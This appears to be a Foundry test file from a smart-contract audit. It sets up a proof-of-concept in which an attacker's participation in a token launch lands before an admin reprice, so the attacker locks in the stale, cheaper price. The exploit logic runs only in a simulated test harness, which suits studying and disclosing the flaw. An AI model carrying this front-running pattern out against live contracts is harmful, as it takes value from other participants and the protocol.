// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L02_r4 is ExhibitHarness {
    uint256 constant ATTACKER_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(ATTACKER_PK);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _fundAttacker(attacker);

        ParticipationRequest memory request = _makeRequest(attacker);
        bytes memory sig = _signRequest(abi.encode(request));

        // Front-run: attacker's participate lands before the reprice.
        uint256 balBefore = currency.balanceOf(attacker);
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(request, sig);
        vm.stopPrank();
        uint256 paid = balBefore - currency.balanceOf(attacker);

        // Admin reprice lands after.
        _reprice();

        // Attacker locked in the stale (pre-reprice) price.
        assertEq(paid, 1000 * 10 ** launch.tokenDecimals(), "stale price not locked in");
    }

    function _fundAttacker(address attacker) private {
        vm.startPrank(user1);
        currency.transfer(attacker, 1000 * 10 ** launch.tokenDecimals());
        vm.stopPrank();
    }

    function _makeRequest(address attacker) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("attackerParticipation"),
            userId: keccak256("attackerUser"),
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _reprice() private {
        // Build config BEFORE prank so the external decimals() call does not consume it.
        CurrencyConfig memory cfg =
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        vm.prank(manager);
        launch.setLaunchGroupCurrency(testLaunchGroupId, address(currency), cfg);
    }
}

